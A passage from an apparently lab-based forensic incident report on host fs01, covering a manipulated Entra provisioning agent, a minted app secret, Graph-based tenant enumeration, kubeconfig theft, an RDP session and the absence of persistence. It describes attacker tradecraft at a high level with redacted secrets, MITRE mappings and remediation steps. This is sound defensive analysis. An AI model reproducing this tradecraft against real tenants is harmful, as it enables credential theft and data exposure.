  `ProvisioningAgent-Admin.evtx`; RunCommand_65–144, 168/169.
- **Analysis:**
  - Service start/stop pairs (System 7036): 21:23:49→52, 21:24:35→37, 21:42:34→37, 23:02:47→50Z; the
    ProvisioningAgent admin log restarts at 21:23:50/21:24:35/21:42:35/23:02:48Z. StartName gMSA
    `pGMSA_59e1fd0b$`; binary path `…\AADConnectProvisioningAgent.exe`.
  - Binaries are dated **Nov 4** (pre-incident); only `AADConnectProvisioningAgent.exe.config` is
    **Dec 5 08:42** — the agent is **pre-installed**, so it must **not** be claimed as attacker-installed.
    The operator *controlled* it (restart + config/payload extraction), which is the finding.
  - RunCommand_168/169 contain `=====SV_SECRET=====` (an app secret value, **redacted here**) and
    `=====SV_TOK=====` (a JWT, redacted); RunCommand_174 shows credential objects created
    (`start=2026-12-06T23:24:43Z`, `end=2028-…`, i.e. a **2-year** secret lifetime). The secret itself
    is **not reproduced anywhere**.
- **Corroboration:** prior Entra findings (F7/F25) show the tenant was reached; DF-49 shows dc01's
  attempt failed, consistent with the operator having succeeded **on fs01** instead.
- **Alternative explanations:** a legitimate admin could restart the agent, but the surrounding
  commands (extract MSI, add app secret, dump agents) are attacker tradecraft, and the restart times
  interleave exactly with the RunCommand sequence.
- **Assessment:** **Hybrid-identity control was exercised from fs01**: the on-prem agent was
  manipulated and a cloud **application credential was minted** for persistence/access. **MITRE:**
  T1098.001, T1528, T1556, T1078.004.
- **Recommendations:** revoke the added app credentials; rotate the gMSA and any agent secrets; audit
  Entra app-credential additions on 2026-12-06; review Provisioning Agent restart/where psGMSA can be
  used.
- **References:** `supporting/fs01_hybrid_identity_notes_redacted.txt`, `findings.md` DF-49.

## DF-54 — fs01: broad Entra / Microsoft Graph collection (users, groups, apps, sites, drives, mail, credentials)

- **Summary:** Using app and admin tokens, the operator enumerated the **whole tenant via Graph**:
  21 users, groups, **6 app registrations + service principals**, SharePoint sites/drives, mail/OneDrive
  metadata, and app credentials — writing the results into `C:\Temp\i267\*` (`users.json`,
  `sites.json`, `ceo.json`, `ceo_mail.json`, `hd_delta.json`, `adm.tok`, `sv.tok`, `sv.secret`).
- **Severity:** High · **Confidence:** **directly-observed** · **Affected assets:** Entra tenant,
  Microsoft 365 (users, groups, mail, SharePoint/OneDrive)
- **Evidence:** `supporting/fs01_host_summary.txt`; RunCommand_137/139/140/149/154/160–175/196–199.
- **Analysis:**
  - `MEMBEROF` (RunCommand_137) returns the operator-created helpdesk principal in
    **Privileged Role Administrator / Global Administrator** scopes; `ROLES` (RunCommand_154) lists
    Security Administrator / Global Administrator / Directory Readers / Privileged Role Administrator.
  - `USERCOUNT=21` with display names/titles (RunCommand_160); app inventory `COUNT=6` incl.
    `SIM-Vendor Cloud Backup Connector (simulated)` (RunCommand_139/140); sites/drives via Graph
    (RunCommand_162–166); credential objects (RunCommand_174); ROPC failures for `cloudadmin`/others
    (RunCommand_196/198, `AADSTS50126`) written to `ropc.json`.
  - Collection artefacts live alongside the share loot under `C:\Temp\i267\` (RunCommand_171 listing).
- **Corroboration:** prior F7/F25 Entra findings; the tokens/artefacts are the on-disk record of the
  same cloud activity.
- **Alternative explanations:** Graph enumeration could be a security-tool baseline; but it was driven
  by the attacker's RunCommand playbook using attacker-minted credentials and staged with the loot.
- **Assessment:** **Tenant-wide information disclosure** via Graph, staged for exfiltration from fs01.
  **MITRE:** T1526, T1087.004, T1213.002, T1119.
- **Recommendations:** assume user/mail/site metadata disclosed; audit Graph API sign-ins by the added
  app identity; revoke tokens.
- **References:** `supporting/fs01_runcommand_playbook_redacted.txt`, prior `findings.md` F7/F25.

## DF-55 — fs01: Kubernetes admin kubeconfig theft and failed API pivot

- **Summary:** The operator read `C:\CorpData\IT\Runbooks\k8s\admin.kubeconfig` (user `k.haddad`,
  server `https://k8s.corp.mizanchain.com:6443`), staged matching client material (`cl.crt/cl.key/cl.pfx`,
  `ca.crt`) in `C:\Temp\i267\`, but the direct API calls to **10.10.3.10:6443 returned `code=000`**
  (no connection) — the k8s pivot **failed at the network**.
- **Severity:** Medium (attempt) · **Confidence:** **directly-observed** · **Affected assets:** fs01,
  Kubernetes control plane (attempted)
- **Evidence:** `supporting/fs01_host_summary.txt`; `/Temp/i267/{admin.kubeconfig,cl.*,ca.crt}`;
  RunCommand_64/187/189–194.
- **Analysis:**
  - RunCommand_187 prints `KCFG1 apiVersion: v1 … server: https://k8s.corp.mizanchain.com:6443 …
    user: k.haddad … current-context: mizan-core-admin`; `cl.key` length 227, `cl.pfx` 1,104 B
    (mtime 23:50–23:53Z).
  - RunCommand_190 resolves `k8s.corp.mizanchain.com → 10.10.3.10`; `TcpTestSucceeded` and the
    `curl`/`kubectl` calls (RunCommand_193/194) return `code=000` / connection refused.
  - The kubeconfig/runbook are **lab-provided** (MZC-QA-CHECK k8s, RunCommand_4/39/43), so their
    **existence is not attacker-created**; the **theft** is.
- **Corroboration:** DF-34/DF-35 (k8s01/k8s02 disk) show the cluster side; no successful k8s access is
  evidenced here.
- **Alternative explanations:** connectivity may have failed due to lab network policy rather than
  intent; either way the outcome is **no k8s access** from fs01.
- **Assessment:** A **failed** extension of the intrusion to the Kubernetes control plane; the
  credential was stolen regardless. **MITRE:** T1552.001, T1550 (attempted), T1078.
- **Recommendations:** rotate the `k.haddad` client certificate and CA trust in the kubeconfig; move
  cluster admin creds off a general file share.
- **References:** `findings.md` DF-28…DF-35, `../correlation/`.

## DF-56 — fs01: interactive RDP session from ws01 as `MIZAN\adm.r.cruz` (20:39:17Z)

- **Summary:** A single inbound **RDP** connection from **10.10.2.10 (ws01)** authenticated to fs01 at
  **2026-12-06T20:39:17Z** as **`MIZAN\adm.r.cruz`** (session 2), which then loaded an interactive
  desktop and disconnected at 20:49:40Z.
- **Severity:** Medium (follow-on) · **Confidence:** **directly-observed** (TS logs) · **corroborated**
  by ws01 memory · **Affected assets:** fs01, ws01, `adm.r.cruz`
- **Evidence:** `TS-RemoteConnectionManager.evtx` (261 20:39:17.396, 1149 20:39:17.512 `ClientAddress=10.10.2.10`,
  263 20:49:40), `TS-LocalSessionManager.evtx` (41/42/21/22 session 2), **`Security.evtx` 4624
  `LogonType=10`** (20:39:19.716928Z + 20:39:19.717102Z, `TargetUserName=adm.r.cruz`, `TargetDomainName=MIZAN`,
  `IpAddress=10.10.2.10`, `LogonProcessName=User32`, `ProcessName=…\svchost.exe`; linked `TargetLogonId`
  0xc1d783 ↔ 0xc1f718) — see `supporting/fs01_security_log_summary.txt`;
  ws01 memory strings (`rdp-connect fs01 as MIZAN\adm.r.cruz`, 2026-12-06T20:39:16.907Z).
- **Analysis:** Two earlier 261 events (19:26:00) had no matching 1149/41 (no session); only the
  20:39:17 connection produced a full session. The session was the **admin's own** `adm.r.cruz`
  account from his workstation, engaged as the file share was being harvested — consistent with the
  operator (or the compromised admin identity) browsing the share interactively.
- **Corroboration:** ws01 memory log line names "fs01 as MIZAN\adm.r.cruz" at 20:39:16.907Z. The
  `Security.evtx` 4624 `LogonType=10` pair at 20:39:19.71Z independently confirms the **source IP
  (`10.10.2.10`) and account (`adm.r.cruz`)** — the same source/identity the TS logs record. The same
  account also made **network (type-3) logons from web01 (10.10.1.20)** at 19:39:36Z and at 23:01:41Z
  (×4) — the 23:01Z cluster sits inside the RunCommand collection window and is separately corroborated
  by the 5145 share-access burst (below).
- **Supplementary share-access detail (Security 5140/5145):** the file shares are used heavily by many
  baseline lab accounts (`d.okafor`, `a.berg`, `svc_settle`, `p.silva`, `n.tanaka`, `l.mansour`,
  `r.cruz`, `o.haddad`) and machine accounts (`WS02$`/`WS03$`/`WS07$`, `fs01$`) throughout the window —
  **normal business access**. The attacker-relevant signal is the **`adm.r.cruz` cluster** at
  **23:43–00:01Z** (5145 per-minute: 30 @23:43, 32 @23:44, 88 @23:50, 32 @00:00) over `Backups$` (152),
  `Finance` (18), `HR` (14), `IT` (11), `C$` (9) and `Projects` (4), which coincides with the RunCommand
  harvest (DF-52). No `1102` (log-cleared) event is present.
- **Alternative explanations:** this may be the legitimate admin's own session rather than the
  operator's hands; recorded as **occurrence**, attribution of *intent* left as inference.
- **Assessment:** Establishes **who/what** touched fs01 interactively at the start of the collection
  window, tying ws01 → fs01 to the `adm.r.cruz` identity. **MITRE:** T1021.001, T1078.002.
- **Recommendations:** review `adm.r.cruz` sessions against HR/its owner; correlate with privileged
  access reviews.
- **References:** `TS-*.evtx` extract, `../memory_forensics/findings.md` MF-22.

## DF-57 — fs01: no attacker boot persistence

- **Summary:** No attacker-created scheduled task, service, `Run`/`RunOnce` value, startup item or WMI
  subscription was recovered on fs01. Task/service autostarts are lab/Microsoft; the operator's
  re-entry channel is the **cloud RunCommand extension**.
- **Severity:** Informational (negative) · **Confidence:** **directly-observed** (enumeration) ·
  **Affected assets:** fs01
- **Evidence:** `supporting/fs01_host_summary.txt`; `/Windows/System32/Tasks` listing; Volatility
  `svcscan` (fs01); `persistence_analysis.md`.
- **Analysis:** Only `Microsoft\…`/`MicrosoftEdgeUpdate*` plus lab `MizanChain\*` and `\IT\*` tasks
  (the latter authored by `MIZAN\r.cruz`, see prior F6). No service installed by the playbook; the
  agent service already existed pre-incident (DF-53).
- **Alternative explanations:** registry persistence could exist in hives not parsed here; but every
  proven attacker action used the cloud channel, and no on-disk autostart artefact was found.
- **Assessment:** Consistent with the **cloud-control-plane re-entry** model. **MITRE:** T1543/T1053/
  T1547 — not observed.
- **Recommendations:** remediate via Azure RBAC/RunCommand lockdown and credential reset, not on-host
  task cleanup.
- **References:** `persistence_analysis.md` (fs01 section), `supporting/fs01_host_summary.txt`.

## Key questions answered (fs01)

1. **Why is fs01 the hybrid-identity host?** It runs the **AAD Connect Provisioning Agent** (gMSA
   `pGMSA_59e1fd0b$`); the operator manipulated it and added a cloud **app secret** (DF-53).
2. **What data left?** `loot.zip` = **191 files / 2,462,555 B**, Treasury-dominated (91 settlement
   batches), plus Entra/Graph collection artefacts (DF-52/DF-54).
3. **Did the k8s pivot succeed?** **No** — API connections to `10.10.3.10:6443` failed `code=000`; the
   kubeconfig was stolen regardless (DF-55).
4. **Who touched fs01 interactively?** `MIZAN\adm.r.cruz` from **ws01 (10.10.2.10)** at 20:39:17Z
   (DF-56).
5. **Persistence?** None (DF-57).
